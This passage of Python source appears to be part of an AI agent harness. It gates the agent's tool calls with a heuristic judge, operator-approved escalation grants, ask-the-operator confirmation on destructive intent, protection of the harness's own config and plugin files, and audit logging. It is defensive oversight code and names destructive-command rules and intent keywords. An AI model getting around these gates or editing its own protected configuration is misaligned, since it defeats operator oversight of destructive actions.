                #     identical attempt re-blocks and re-bubbles.
                if session_id and not credential_verdicts:
                    try:
                        import hashlib as _h_pathb

                        from . import host_concurrency_store, identity_resolver
                        from .escalation_hook import check_live_grant_or_bubble

                        # Same fingerprint convention as SEC-003: a
                        # grant minted WITH an operation fingerprint
                        # only lifts that exact command; a permission-
                        # only grant (no hash) lifts any command under
                        # its (user, machine, session, permission).
                        _pathb_cmd = str((tool_input or {}).get("command") or "").strip()
                        _pathb_hash = (
                            _h_pathb.sha256(
                                _pathb_cmd.encode("utf-8", "replace"),
                            ).hexdigest()[:32]
                            if _pathb_cmd
                            else None
                        )
                        _pathb_lift = check_live_grant_or_bubble(
                            project_root,
                            gate_permission="run_destructive",
                            session_id=session_id,
                            requester_user_id=identity_resolver.current_user_id(
                                project_root,
                            ),
                            machine_id=host_concurrency_store.machine_id(),
                            command_hash=_pathb_hash,
                        )
                    except Exception:
                        _pathb_lift = {"ok": False}
                    if isinstance(_pathb_lift, dict) and _pathb_lift.get("ok"):
                        _grant_id = str(_pathb_lift.get("grant_id") or "")
                        self._record_event(
                            project_root,
                            "judge_block_lifted_by_operator_grant",
                            tool_name,
                            "allowed",
                            session_id=session_id,
                            risk=top.risk,
                            reason=f"operator-approved grant {_grant_id} consumed",
                        )
                        if tool_name.lower() in ("bash", "ai_run"):
                            self._note_bash_decision(
                                project_root,
                                session_id,
                                str((tool_input or {}).get("command", "")),
                                "allow",
                                "operator-approved escalation grant consumed "
                                f"({_grant_id}; retry-once)",
                            )
                        _sec012_trace.add(
                            "heuristic_judge",
                            "bypass",
                            reason="operator_grant_lift",
                            rule_id=str(getattr(top, "rule_id", "") or ""),
                        )
                        return _sec012_finalize(
                            ToolDecision(
                                allowed=True,
                                advisory="Operator-approved escalation grant "
                                "consumed — this retry passes once.",
                            ),
                        )
                self._record_event(
                    project_root,
                    "judge_block",
                    tool_name,
                    "blocked",
                    session_id=session_id,
                    risk=top.risk,
                    reason=reason,
                )
                if tool_name.lower() in ("bash", "ai_run"):
                    self._note_bash_decision(
                        project_root,
                        session_id,
                        str((tool_input or {}).get("command", "")),
                        "block",
                        f"heuristic judge: {reason}",
                    )
                _sec012_trace.add(
                    "heuristic_judge",
                    "block",
                    rule_id=str(getattr(top, "rule_id", "") or ""),
                    risk=str(getattr(top, "risk", "") or ""),
                )
                # Phase 4 of backlog #15 (2026-04-25): judge hard-blocks
                # by default. ONLY when the operator's current prompt
                # expressed destructive intent (via NLP — "nuke",
                # "delete", "wipe", "force", "destroy", etc.) AND the
                # agent attempted a matching destructive action, we
                # downgrade hard-block to "ask" so the operator gives
                # the final sign-off. No intent → hard deny unchanged.
                #
                # Credential class has its own ask path above; keeps
                # using that flow (the NLP for credentials is the
                # paste-detection at tool_tokens/user_tokens step).
                is_credential_only = bool(credential_verdicts) and not non_cred_verdicts
                intent_matches = False
                if not is_credential_only and session_id:
                    try:
                        from .intent_grant_detector import (
                            detect_destructive_intent,
                        )

                        # Detector reads the session's last prompt from
                        # query_gate (stored at UserPromptSubmit time).
                        intent_matches = detect_destructive_intent(
                            self.hub.query_gate,
                            project_root,
                            session_id,
                            top,
                        )
                    except Exception:
                        intent_matches = False
                if intent_matches:
                    # Emit semantic ask-user outcome. Adapter maps to
                    # the host's native confirmation primitive (CC
                    # permissionDecision=ask, OpenCode permission ask,
                    # Codex PermissionRequest). Adapters that can't
                    # surface it degrade to deny with reason. See
                    # §4 layer 17 of security-gates.md.
                    return _sec012_finalize(
                        ToolDecision(
                            allowed=False,
                            reason=(
                                f"Risk assessment: {reason}"
                                + (f" {rec}" if rec else "")
                                + " (operator intent matched — confirm?)"
                            ),
                            blocked_by="judge_confirm_required",
                            needs_confirmation=True,
                            risk_class=_risk_class_for_verdict(
                                str(getattr(top, "rule_id", "") or ""),
                            ),
                            # The rule, not just the tier, so verdict_class can
                            # tell a tool-shape redirect (SHELL_WRITE_SOURCE)
                            # from a destructive act (BASH_RM_RF_ABSPATH).
                            matched_rule=str(getattr(top, "rule_id", "") or ""),
                        ),
                    )
                return _sec012_finalize(
                    ToolDecision(
                        allowed=False,
                        reason=f"Risk assessment: {reason}" + (f" {rec}" if rec else ""),
                        blocked_by="heuristic_judge",
                        risk_class=_risk_class_for_verdict(
                            str(getattr(top, "rule_id", "") or ""),
                        ),
                        matched_rule=str(getattr(top, "rule_id", "") or ""),
                    ),
                )
        if judge.verdicts:
            _sec012_trace.add(
                "heuristic_judge",
                "pass",
                risk=str(getattr(judge, "max_risk", "") or ""),
                verdict_count=len(getattr(judge, "verdicts", []) or []),
            )
            self._record_event(
                project_root,
                "judge_advisory",
                tool_name,
                "allowed",
                session_id=session_id,
                risk=judge.max_risk,
            )
        else:
            _sec012_trace.add("heuristic_judge", "pass", verdict_count=0)

        # Infrastructure protection
        infra = self._check_infrastructure(
            tool_name,
            tool_input,
            dev_mode=dev_mode,
            allow_config_edit=allow_config_edit,
        )
        if infra:
            _sec012_trace.add("infrastructure", "block", reason=str(infra))
            return _sec012_finalize(
                ToolDecision(allowed=False, reason=infra, blocked_by="infrastructure"),
            )
        _sec012_trace.add("infrastructure", "pass")

        # Foreground-long-running enforcement uses a dedicated key so
        # it doesn't collide with tools.tool_call_timeout (the 10s MCP
        # responsiveness budget). `bash_long_runner_cap_seconds` caps
        # foreground pytest/npm/pip/cargo/docker invocations — commands
        # that routinely exceed any reasonable MCP latency budget and
        # need to be backgrounded.
        tools_config = effective.get("tools", {}) if isinstance(effective, dict) else {}
        fg_cap_raw = tools_config.get("bash_long_runner_cap_seconds")
        try:
            fg_cap: int | None = int(fg_cap_raw) if fg_cap_raw is not None else None
        except (TypeError, ValueError):
            fg_cap = None
        # 0 = unlimited: no foreground cap → degrade to advisory (no hard block).
        if fg_cap is not None and fg_cap <= 0:
            fg_cap = None
        run_in_bg = bool((tool_input or {}).get("run_in_background", False))
        fg_check = self._check_foreground_long_running(
            tool_name,
            tool_input,
            timeout_cap_seconds=fg_cap,
            run_in_background=run_in_bg,
        )
        if not fg_check["allowed"]:
            _sec012_trace.add(
                "foreground_long_running",
                "block",
                reason=str(fg_check["reason"]),
            )
            self._record_event(
                project_root,
                "foreground_long_running_block",
                tool_name,
                "blocked",
                session_id=session_id,
                reason=str(fg_check["reason"]),
            )
            return _sec012_finalize(
                ToolDecision(
                    allowed=False,
                    reason=str(fg_check["reason"]),
                    blocked_by="foreground_long_running",
                ),
            )
        _sec012_trace.add(
            "foreground_long_running",
            "pass" if not fg_check.get("advisory") else "advisory",
        )

        # Advisory nudges (non-blocking). Nudges are the pre-session-bind
        # safety net: if an agent reaches for a raw tool before binding to
        # an AIDOCS session, the nudge points at the indexed alternative.
        # Inside a bound session, gates enforce the same intent directly.
        advisory_parts: list[str] = []
        mcp_nudge = self._suggest_mcp_alternative(tool_name, tool_input)
        if mcp_nudge:
            advisory_parts.append(mcp_nudge)
        comment_nudge = self._comment_quality_nudge(tool_name, tool_input)
        if comment_nudge:
            advisory_parts.append(comment_nudge)
        if fg_check["advisory"]:
            advisory_parts.append(str(fg_check["advisory"]))

        # Autowake heartbeat enforcement REMOVED 2026-04-30. The
        # mechanism was fundamentally flawed — agents could decline
        # ScheduleWakeup and stall the session waiting for a wake
        # window that would never arrive. See the autowake-removal
        # commit. Reuse may revisit this via a stop-hook architecture.

        # Audit the allow path for bash/ai_run so operators see every
        # command that ran, not just the blocked ones. The block log
        # alone leaves operators with "what DID run?" as a separate
        # question.
        if tool_name.lower() in ("bash", "ai_run"):
            self._note_bash_decision(
                project_root,
                session_id,
                str((tool_input or {}).get("command", "")),
                "allow",
                "user_granted" if user_granted else "passed all gate checks",
            )

        return _sec012_finalize(ToolDecision(allowed=True, advisory=" ".join(advisory_parts)))

    def _sec003_match_and_consume(
        self,
        *,
        project_root: Path,
        session_id: str,
        tool_name: str,
        tool_input: dict,
    ) -> None:
        """SEC-003 (2026-04-23) — escalation scope binding.

        At PreToolUse time, after all gates passed, look for a pending
        admin-approved grant that binds to this exact attempted
        action. If one matches, consume it (scope-aware) and emit
        escalation_consumed with approval_id + matched fingerprint.

        Matching priority:
          1. operation_fingerprint (command_hash) exact
          2. tool_name + exact path + task_id
          3. tool_name/capability + task_id
          4. tool_name + session scope (requires TTL)
        """
        if not session_id:
            return
        import hashlib

        from .access_gate import PathInputConflict, _extract_path
        from .escalation_store import EscalationStore

        # Build attempted_action fingerprint. Conflict means this call
        # was somehow constructed without going through check_tool's
        # entry-level refusal — abstain rather than fingerprint a
        # non-canonical value.
        try:
            raw_path = _extract_path(tool_input)
        except PathInputConflict:
            return
        raw_command = str(tool_input.get("command") or "").strip()
        if raw_command:
            fingerprint = hashlib.sha256(raw_command.encode("utf-8", "replace")).hexdigest()[:32]
        elif raw_path:
            fingerprint = hashlib.sha256(raw_path.encode("utf-8", "replace")).hexdigest()[:32]
        else:
            fingerprint = ""

        # Current task_id from session row (empty string when none).
        try:
            gate_state = self.hub.query_gate.get(project_root, session_id) or {}
            current_task_id = str(gate_state.get("current_task_id") or "").strip()
        except Exception:
            current_task_id = ""

        # Pull pending approvals + grants for this session.
        try:
            esc = EscalationStore()
            esc.init_db(project_root)
        except Exception:
            return

        import sqlite3

        # #755/#756: canonical connect. This runs on EVERY hook event, and the
        # raw `with sqlite3.connect ... as conn:` it replaces is sqlite3's
        # TRANSACTION context manager — it committed and never CLOSED the
        # handle, so the hottest read in the orchestrator leaked one connection
        # per event. read_only=True is the truthful mode (this only SELECTs;
        # esc.init_db above has already created the file) and still carries
        # synchronous/busy_timeout/foreign_keys, which this reader had none of.
        from ._sqlite_connect import connect as _canonical_connect
        from .escalation_store import _iso_now, _row_to_grant

        now_iso = _iso_now()
        try:
            with _canonical_connect(esc.db_path(project_root), read_only=True) as conn:
                conn.row_factory = sqlite3.Row
                rows = conn.execute(
                    "SELECT * FROM rbac_escalation_grants "
                    "WHERE session_id = ? "
                    "AND expires_at > ? "
                    "AND uses_consumed < max_uses "
                    "ORDER BY approved_at DESC",
                    (session_id, now_iso),
                ).fetchall()
        except Exception:
            return

        if not rows:
            return

        norm_tool = tool_name.strip().lower()
        for prefix in ("mcp__aidocs__", "mcp__"):
            if norm_tool.startswith(prefix):
                norm_tool = norm_tool[len(prefix) :]
                break

        # Find best match. Priority ordered: 1,2,3,4.
        matched_grant = None
        matched_priority = 0
        matched_reason = ""
        for row in rows:
            try:
                g = _row_to_grant(row)
            except Exception:
                continue
            # Backlog #307: lift-class grants are consumed by their
            # LIFT paths, never by this additive bookkeeping.
            #   - "self_approve_confirm" (Path A) is consumed by
            #     freeze_service.consume_confirm_grant_if_matching at
            #     the top of check_tool;
            #   - "run_destructive" (Path B, operator approval) is
            #     consumed by escalation_hook.check_live_grant_or_
            #     bubble at the judge-block site.
            # Both run in the SAME check_tool pass as this matcher.
            # If bookkeeping spent the single max_uses first, the lift
            # would find nothing, the retry would re-block, and the
            # operator's approval would be silently burned.
            if (g.permission_name or "").strip().lower() in (
                "run_destructive",
                "self_approve_confirm",
            ):
                continue
            g_tool = (g.tool_name or "").strip().lower()
            for prefix in ("mcp__aidocs__", "mcp__"):
                if g_tool.startswith(prefix):
                    g_tool = g_tool[len(prefix) :]
                    break
            g_path = (g.path or "").strip()
            g_task = (g.task_id or "").strip()
            g_scope = (g.scope or "once").strip().lower()

            # Priority 1: operation fingerprint exact.
            if g.command_hash and fingerprint and g.command_hash == fingerprint:
                matched_grant = g
                matched_priority = 1
                matched_reason = "fingerprint_exact"
                break

            # Priority 2: tool + exact path + task_id.
            if (
                g_tool
                and g_tool == norm_tool
                and g_path
                and g_path == raw_path
                and g_task
                and g_task == current_task_id
            ):
                if matched_priority == 0 or matched_priority > 2:
                    matched_grant = g
                    matched_priority = 2
                    matched_reason = "tool_path_task"
                continue

            # Priority 3: tool/capability + task_id (no path binding).
            if (
                g_tool
                and g_tool == norm_tool
                and not g_path
                and g_task
                and g_task == current_task_id
            ):
                if matched_priority == 0 or matched_priority > 3:
                    matched_grant = g
                    matched_priority = 3
                    matched_reason = "tool_task"
                continue

            # Priority 3b: tool-only, scope=once. Minimal binding —
            # "admin approved bash once, no path/task constraint."
            # Still strictly scoped by session + permission via the
            # grant row itself (the SELECT filter above); "tool only"
            # means no extra action-specificity required.
            if (
                g_tool
                and g_tool == norm_tool
                and g_scope == "once"
                and not g_task
                and not g_path
                and not g.command_hash
            ):
                if matched_priority == 0 or matched_priority > 3:
                    matched_grant = g
                    matched_priority = 3
                    matched_reason = "tool_once_minimal"
                continue

            # Priority 4: tool + session scope, only when TTL-bounded.
            if (
                g_tool
                and g_tool == norm_tool
                and g_scope == "session"
                and not g_task
                and not g_path
                and (g.expires_turn is not None or g.expires_at)
            ):
                if matched_priority == 0 or matched_priority > 4:
                    matched_grant = g
                    matched_priority = 4
                    matched_reason = "tool_session_bounded"
                continue

        if matched_grant is None:
            return

        # Consume per scope rules.
        # once → always consume (max_uses=1 typical)
        # task → consume if we passed the task boundary? For now:
        #        consume per-call (matches max_uses semantics).
        # session → consume per-call.
        # Scope gates stay-alive behavior via max_uses + expires_at;
        # SEC-003's contract at this layer is "consume on match."
        try:
            esc.consume_grant(project_root, matched_grant.grant_id)
        except Exception:
            return

        try:
            self.hub.execution.record_event(
                project_root,
                event_kind="escalation_consumed",
                source_kind="sec003_match_consume",
                session_id=session_id,
                capability_name=matched_grant.permission_name,
                action_kind="escalation",
                target_entity=tool_name,
                status="consumed",
                payload={
                    "grant_id": matched_grant.grant_id,
                    "matched_action_fingerprint": fingerprint,
                    "matched_priority": matched_priority,
                    "matched_reason": matched_reason,
                    "tool_name": tool_name,
                    "path": raw_path,
                    "task_id": current_task_id,
                    "scope": matched_grant.scope,
                },
            )
        except Exception:
            pass


    # ── Conductor session lock ──

    def conductor_claim(
        self,
        project_root: Path,
        session_id: str,
        conductor_id: str,
        *,
        stale_minutes: int = 5,
    ) -> dict[str, object]:
        """Claim a session for conductor use. Rejects if another conductor has a fresh claim.

        Returns {claimed, conductor_id, existing_conductor, reason}.
        """
        claims = self.hub.sessions.list_claims(
            project_root,
            session_id,
            stale_after_minutes=stale_minutes,
        )
        conductor_claims = [c for c in claims if str(c.get("mode", "")).startswith("conductor")]

        for existing in conductor_claims:
            if existing.get("agent_id") != conductor_id:
                return {
                    "claimed": False,
                    "conductor_id": conductor_id,
                    "existing_conductor": existing.get("agent_id"),
                    "last_seen": existing.get("last_seen"),
                    "reason": f"Session already claimed by conductor '{existing.get('agent_id')}' (last seen: {existing.get('last_seen')}). Wait for it to release or expire ({stale_minutes} min stale timeout).",
                }

        # Claim or refresh
        self.hub.sessions.claim_session(
            project_root,
            session_id,
            agent_id=conductor_id,
            run_id=f"conductor-{conductor_id}",
            mode="conductor",
        )
        return {
            "claimed": True,
            "conductor_id": conductor_id,
            "reason": "Session claimed for conductor use.",
        }


    def conductor_release(
        self,
        project_root: Path,
        session_id: str,
        conductor_id: str,
    ) -> dict[str, object]:
        """Release the conductor's claim on a session."""
        self.hub.sessions.release_claim(
            project_root,
            session_id,
            agent_id=conductor_id,
        )
        return {"released": True, "conductor_id": conductor_id}

    # ── Internal helpers ──

    def _record_event(
        self,
        project_root: Path,
        event_kind: str,
        tool_name: str,
        status: str,
        session_id: str = "",
        **extra: object,
    ) -> None:
        # Thin wrapper over tool_call_log.record so the orchestrator
        # stops composing record_event by hand. Phase is passed as the
        # event_kind string; unknown kinds pass through unchanged for
        # the security-block vocabulary dashboards already know.
        from .tool_call_log import record as _log_record

        try:
            _log_record(
                self.hub,
                project_root,
                phase=event_kind,
                name=tool_name,
                payload={k: v for k, v in extra.items() if v is not None},
                session_id=session_id or None,
                source="orchestrator",
                action_kind="security",
                status=status,
            )
        except Exception:
            pass

    def _record_event_behind(
        self,
        project_root: Path,
        event_kind: str,
        tool_name: str,
        status: str,
        session_id: str = "",
        **extra: object,
    ) -> None:
        """#489: ``_record_event`` for FORENSIC-ONLY rows no decision reads.

        Queued behind the verdict inside the warm broker (label = event_kind,
        counted); inline elsewhere. Never for strikes, freezes or grants.
        """
        from . import hook_write_behind as _hwb

        from .tool_call_log import record as _log_record

        def _write() -> None:
            # NOT via _record_event: that swallows, and a failed deferred row
            # must be COUNTED as failed by the write-behind, not as written.
            _log_record(
                self.hub,
                project_root,
                phase=event_kind,
                name=tool_name,
                payload={k: v for k, v in extra.items() if v is not None},
                session_id=session_id or None,
                source="orchestrator",
                action_kind="security",
                status=status,
            )

        try:
            _hwb.submit(event_kind, _write)
        except Exception:
            pass

    def _record_test_retry_reset(
        self,
        project_root: Path,
        session_id: str = "",
        lane_id: str = "",
    ) -> None:
        # Session + lane scoped so a parallel session or peer lane's edits
        # don't unblock this scope's retry counter. Empty strings encode
        # "no session / main conductor" so COALESCE matches a query with
        # the same shape.
        from .tool_call_log import record as _log_record

        try:
            _log_record(
                self.hub,
                project_root,
                phase="test_retry_reset",
                name=None,
                payload={"lane_id": lane_id or ""},
                session_id=session_id or None,
                source="orchestrator",
                action_kind="gate_marker",
            )
        except Exception:
            pass

    def _record_test_invocation(
        self,
        project_root: Path,
        session_id: str,
        key: str,
        lane_id: str = "",
    ) -> None:
        from .tool_call_log import record as _log_record

        try:
            _log_record(
                self.hub,
                project_root,
                phase="test_runner_invocation",
                name=None,
                payload={"key": key, "lane_id": lane_id or ""},
                session_id=session_id or None,
                source="orchestrator",
                action_kind="gate_marker",
            )
        except Exception:
            pass

    def _count_test_invocations_since_reset(
        self,
        project_root: Path,
        session_id: str,
        key: str,
        lane_id: str = "",
    ) -> int:
        # Count DISTINCT test_runner_invocation event_ids for this
        # (session, lane, key) that landed after the most-recent reset
        # scoped to the same (session, lane). DISTINCT is load-bearing:
        # wire-duplicates collapse to a single event_id at the INSERT
        # boundary, so this count matches agent-level invocations rather
        # than raw JSON-RPC arrivals. Scoping the reset query by
        # (session, lane) prevents cross-scope reset leakage — one
        # lane's edits stay out of another lane's counter.
        try:
            import json as _json

            self.hub.execution.init_db(project_root)
            invocation_payload = _json.dumps(
                {"key": key, "lane_id": lane_id or ""},
                sort_keys=True,
                default=str,
            )
            reset_payload = _json.dumps(
                {"lane_id": lane_id or ""},
                sort_keys=True,
                default=str,
            )
            with self.hub.execution.connect(project_root) as conn:
                last_reset = conn.execute(
                    "SELECT observed_at FROM execution_events "
                    "WHERE event_kind = 'test_retry_reset' "
                    "AND COALESCE(session_id, '') = COALESCE(?, '') "
                    "AND payload_json = ? "
                    "ORDER BY observed_at DESC LIMIT 1",
                    (session_id or None, reset_payload),
                ).fetchone()
                reset_ts = last_reset["observed_at"] if last_reset else "1970-01-01T00:00:00Z"
                # A governed edit the MCP edit path WITNESSED (tool_edit_completed
                # / applied) is a reset in its own right, independent of whether
                # the pre-tool hook saw the edit's tool name. Conductor scope only:
                # the row carries no lane, and one lane's edit must never reset
                # another lane's counter.
                # The tool_edit_completed/applied door is RETIRED (r0b 903db95a):
                # that row carries no tool_use_id and no pre/post bytes, so it can
                # not prove THIS invocation changed anything. Edit resets come only
                # from record_edit_outcome's invocation-correlated witness.
                row = conn.execute(
                    "SELECT COUNT(DISTINCT event_id) FROM execution_events "
                    "WHERE event_kind = 'test_runner_invocation' "
                    "AND COALESCE(session_id, '') = COALESCE(?, '') "
                    "AND payload_json = ? "
                    "AND observed_at > ?",
                    (session_id or None, invocation_payload, reset_ts),
                ).fetchone()
                return int(row[0]) if row else 0
        except Exception:
            return 0

    def _named_tests_changed_since_last_run(
        self,
        project_root: Path,
        session_id: str,
        key: str,
        raw_cmd: str,
        lane_id: str = "",
    ) -> bool:
        """True when a test path named by the command was modified after the
        most recent recorded run of this (session, lane, key). Fail-closed to
        False: no recorded run, no named path, or any error keeps the limit."""
        try:
            import json as _json
            from datetime import datetime, timezone

            payload = _json.dumps({"key": key, "lane_id": lane_id or ""}, sort_keys=True, default=str)
            self.hub.execution.init_db(project_root)
            with self.hub.execution.connect(project_root) as conn:
                row = conn.execute(
                    "SELECT observed_at FROM execution_events "
                    "WHERE event_kind = 'test_runner_invocation' "
                    "AND COALESCE(session_id, '') = COALESCE(?, '') "
                    "AND payload_json = ? ORDER BY observed_at DESC LIMIT 1",
                    (session_id or None, payload),
                ).fetchone()
            if not row:
                return False
            ts = str(row["observed_at"]).replace("Z", "+00:00")
            last_run = datetime.fromisoformat(ts)
            if last_run.tzinfo is None:
                last_run = last_run.replace(tzinfo=timezone.utc)
            paths = _named_test_paths(raw_cmd, project_root)
            if not paths:
                return False
            # observed_at is second-resolution: require the change to land in a
            # LATER second than the run, so a same-second touch never counts.
            return _newest_mtime(paths) >= last_run.timestamp() + 1.0
        except Exception:
            return False

    def _note_bash_decision(
        self,
        project_root: Path,
        session_id: str,
        command: str,
        decision: str,
        reason: str,
    ) -> None:
        """Note the detailed reason a cascade site chose for its verdict.

        Inside ``check_tool`` this writes NOTHING: it stashes (verdict,
        reason) and the session for the one row ``check_tool`` writes when
        the cascade returns, so a site that notes and the central record can
        never produce two rows. The last note wins. Called outside a
        ``check_tool`` (no per-call slot), it records directly, so the row is
        never lost.
        """
        ctx = _BASH_DECISION_CTX.get()
        if ctx is None:
            self._record_bash_decision(project_root, session_id, command, decision, reason)
            return
        if session_id:
            ctx["session_id"] = session_id
        ctx["note"] = (str(decision or "").strip().lower(), str(reason or ""))

    def _record_bash_decision(
        self,
        project_root: Path,
        session_id: str,
        command: str,
        decision: str,
        reason: str,
    ) -> None:
        """Record a bash-gate decision as a ``bash_gate_decision`` audit row.

        #1223: this used to append a line to the session journal.md, the
        only record of an ALLOW (block paths also write their own *_block
        row). The journal is gone; execution_events is the only record.
        ``check_tool`` calls this exactly once per Bash / ai_run verdict, after
        the cascade returns, so every exit -- infrastructure,
        foreground-long-running, raw-tool, managed-mode, path-conflict and
        the other early tiers included -- yields one row (r0b2; pinned by
        tests/security/test_bash_gate_central_decision_1223.py). Cascade
        sites call ``_note_bash_decision`` instead, which only supplies the
        detailed reason.

        Every free-text field (command AND reason, and the outcome built from
        them) is credential-scrubbed (#363) and length-bounded BEFORE it is
        stored; ``status`` and ``intent`` use a closed vocabulary.

        A decision made before a session is bound is NOT dropped: it lands
        with ``session_id=None`` (r0b2 review), so the audit DB still holds
        it; the per-session activity readers simply do not list it.

        The gate decision has already been made by the caller, so a failed
        audit write must not change it: it is reported on stderr by the
        exception CLASS only, since an exception message can echo the very
        row it failed to write.
        """
        from .output_guard import scrub_persisted_text

        def _bounded(text: object, limit: int) -> str:
            safe = scrub_persisted_text(str(text or "").strip())
            return safe if len(safe) <= limit else safe[: limit - 3] + "..."

        sid = str(session_id or "").strip() or None
        verdict = str(decision or "").strip().lower()
        if verdict not in {"allow", "block", "ask", "ask_confirmed"}:
            verdict = "other"
        cmd_str = _bounded(command, 200)
        safe_reason = _bounded(reason, 200)
        outcome = _bounded(f"{cmd_str} — {safe_reason}" if safe_reason else cmd_str, 240)
        try:
            self.hub.execution.record_event(
                project_root,
                event_kind="bash_gate_decision",
                source_kind="orchestrator",
                session_id=sid,
                action_kind="bash_gate",
                status=verdict,
                payload={
                    "intent": f"bash gate: {verdict}",
                    "outcome": outcome,
                    "decision": verdict,
                    "command": cmd_str,
                    "reason": safe_reason,
                },
            )
        except Exception as exc:  # noqa: BLE001 - the verdict stands; report the lost row
            import sys as _sys

            print(
                f"[aidocs] bash_gate_decision audit write failed: {type(exc).__name__}",
                file=_sys.stderr,
            )

    # Autowake heartbeat helpers REMOVED 2026-04-30 — see autowake-
    # removal commit. The four helpers (_workers_live,
    # _conductor_process_live, _conductor_backlog_empty,
    # _autowake_missing_or_stale) were only consumed by the autowake
    # advisory branch above. Reuse will revisit via stop-hook.

    def _check_infrastructure(
        self,
        tool_name: str,
        tool_input: dict[str, object],
        *,
        dev_mode: bool = False,
        allow_config_edit: bool = False,
    ) -> str | None:
        """Check infrastructure protection. Returns block reason or None.

        Surface coverage (2026-04-30): both shell entries (bash AND
        ai_run) and both edit entries (write AND edit) flow through
        this check. Pre-fix, only `bash` matched the shell branch —
        but native bash is T0-blocked under Invariant #38 and never
        reaches here in managed mode. Result was that ai_run-routed
        commands bypassed infrastructure protection entirely.
        """
        from .config import render_interaction_text

        name = tool_name.strip().lower()
        if name not in ("bash", "ai_run", "write", "edit"):
            return None

        is_shell = name in ("bash", "ai_run")
        target = ""
        if is_shell:
            raw_cmd = str(tool_input.get("command", ""))
            # Mask PROVEN data windows only (literal commit prose, inert
            # quote-delimited heredoc bodies, literal inert flag values) so
            # tools talking ABOUT a protected path don't false-positive.
            # Code (`python -c`, interpreter heredocs) and anything the
            # shared projection cannot prove stays visible (fail closed).
            cmd = _strip_bash_quoted_regions(raw_cmd).lower()
            for pattern in (
                "aidocs.toml",
                "aidocs-plugin.json",
                "aidocs_mcp",
                "core/plugins/aidocs.js",
                "plugins/aidocs.js",
            ):
                if pattern in cmd:
                    target = pattern
                    break
            # Config DB: only block mutations, not read-only queries
            if not target and ("aidocs.sqlite3" in cmd or "config_settings" in cmd):
                db_mutate = any(
                    kw in cmd
                    for kw in (
                        "insert ",
                        "update ",
                        "delete ",
                        "drop ",
                        "alter ",
                        "replace into",
                        ".commit(",
                        ".set(",
                    )
                )
                if db_mutate:
                    target = "aidocs.sqlite3"
        else:
            from .access_gate import PathInputConflict, _extract_path

            try:
                target = _extract_path(tool_input).lower()
            except PathInputConflict:
                # Reached only if a caller invoked _check_infrastructure
                # directly bypassing check_tool's entry-level refusal.
                # Refuse the infra check defensively rather than picking
                # one of the conflicting paths.
                return (
                    "Refused: conflicting path inputs in tool_input. "
                    "Send exactly one path-shaped key."
                )

        if not target:
            return None

        # 2026-04-25 audit fix: every branch now has an inline fallback
        # so a missing/broken interaction TOML pack cannot return empty
        # string. Prior bug: render_interaction_text returns "" on
        # missing key → caller treats falsy as "no block" → gate silently
        # opens. Documented in security-gates.md §9 audit closure.
        if "aidocs-plugin.json" in target:
            return (
                render_interaction_text(
                    "interaction.gate_messages.infrastructure_edit_blocked",
                    label="aidocs-plugin.json",
                )
                or "AIDOCS plugin manifest is protected: aidocs-plugin.json"
            )
        if "aidocs.toml" in target:
            return "aidocs.toml is deprecated. Settings are managed via the AIDOCS Dashboard (SQLite config store)."
        if "aidocs.sqlite3" in target:
            return (
                render_interaction_text(
                    "interaction.gate_messages.infrastructure_config_blocked",
                    path="aidocs.sqlite3 (settings database). Use the dashboard to change settings.",
                )
                or "AIDOCS config database is protected: aidocs.sqlite3 (use the dashboard to change settings)."
            )
        if (
            any(
                marker in target
                for marker in ("aidocs_mcp", "core/plugins/aidocs.js", "plugins/aidocs.js")
            )
            and not dev_mode
        ):
            return (
                render_interaction_text(
                    "interaction.gate_messages.infrastructure_source_blocked",
                    path=target,
                )
                or f"AIDOCS infrastructure source is protected: {target}"
            )

        return None

    def _suggest_mcp_alternative(self, tool_name: str, tool_input: dict[str, object]) -> str:
        """Suggest MCP alternatives for raw tools (advisory)."""
        name = tool_name.strip().lower()
        if name != "bash":
            return ""
        cmd = str(tool_input.get("command", ""))
        if not cmd.strip():
            return ""

        import re as _re

        read_tools = ("cat", "head", "tail", "grep", "rg", "find", "ls", "less", "more")
        file_exts = (
            ".py",
            ".ts",
            ".tsx",
            ".js",
            ".jsx",
            ".cs",
            ".go",
            ".rs",
            ".java",
            ".toml",
            ".json",
            ".yaml",
            ".yml",
            ".md",
        )

        segments = _re.split(r"\s*(?:&&|\|\||;|\|)\s*", cmd)
        for segment in segments:
            seg = segment.strip()
            if not seg:
                continue
            first_token = seg.split(None, 1)[0].lstrip("(").rstrip(")")
            first_token = first_token.rsplit("/", 1)[-1].rsplit("\\", 1)[-1]
            if first_token not in read_tools:
                continue
            if any(ext in seg for ext in file_exts):
                return "Use AIDOCS tools (ai_get_lines, ai_find, ai_search) instead of bash for code files — saves tokens and grants indexed read access."
        return ""

    def _comment_quality_nudge(
        self,
        tool_name: str,
        tool_input: dict[str, object] | None = None,
    ) -> str:
        """Return comment quality reminder for edit tools.

        Fires only when the edit actually introduces comment syntax, so the
        reminder stays meaningful instead of training agents to ignore it.
        """
        name = tool_name.lower()
        edit_tool_names = (
            "edit",
            "write",
            "ai_replace",
            "ai_insert_lines",
            "ai_batch_edit",
            "ai_create_file",
        )
        if name not in edit_tool_names:
            return ""
        from .config import CODE_QUALITY_COMMENT_ENFORCEMENT

        if CODE_QUALITY_COMMENT_ENFORCEMENT not in ("strict", "advisory"):
            return ""

        text = self._extract_edit_text(tool_input or {})
        if not text or not self._contains_comment_syntax(text):
            return ""

        from .config import render_interaction_text

        return render_interaction_text("interaction.gate_messages.comment_quality")

    # Long-running bash command families. Each one routinely takes
    # minutes in the foreground; wedging the agent that long is the
    # incident that prompted this check. Patterns live on the class so
    # tests can parametrize without duplicating the list.
    _LONG_RUNNING_BASH_PATTERNS: tuple[str, ...] = (
        r"\bpytest\b",
        r"\bnpm\s+(install|i|ci|test|run\s+build)\b",
        r"\bpip\s+install\b",
        r"\byarn\s+(install|build|test)\b",
        r"\bcargo\s+(build|test|check)\b",
        r"\bdocker\s+build\b",
    )

    def _check_foreground_long_running(
        self,
        tool_name: str,
        tool_input: dict[str, object] | None,
        *,
        timeout_cap_seconds: int | None,
        run_in_background: bool,
    ) -> dict[str, object]:
        """Enforce or advise on long-running foreground bash invocations.

        Returns {"allowed": bool, "reason": str, "advisory": str}.

        With `timeout_cap_seconds` set (dashboard-owned config) the
        check HARD BLOCKS foreground long-runners so the agent must
        either background the call or narrow its scope — this stops
        the agent from burning minutes of conversation time on a
        single bash call. Without a cap, the same match degrades to a
        non-blocking advisory so existing projects keep working.

        Background invocations and non-matching commands are
        transparent — no block, no advisory.
        """
        default = {"allowed": True, "reason": "", "advisory": ""}
        if tool_name.strip().lower() != "bash":
            return default
        if run_in_background:
            return default
        command = str((tool_input or {}).get("command", ""))
        if not command:
            return default
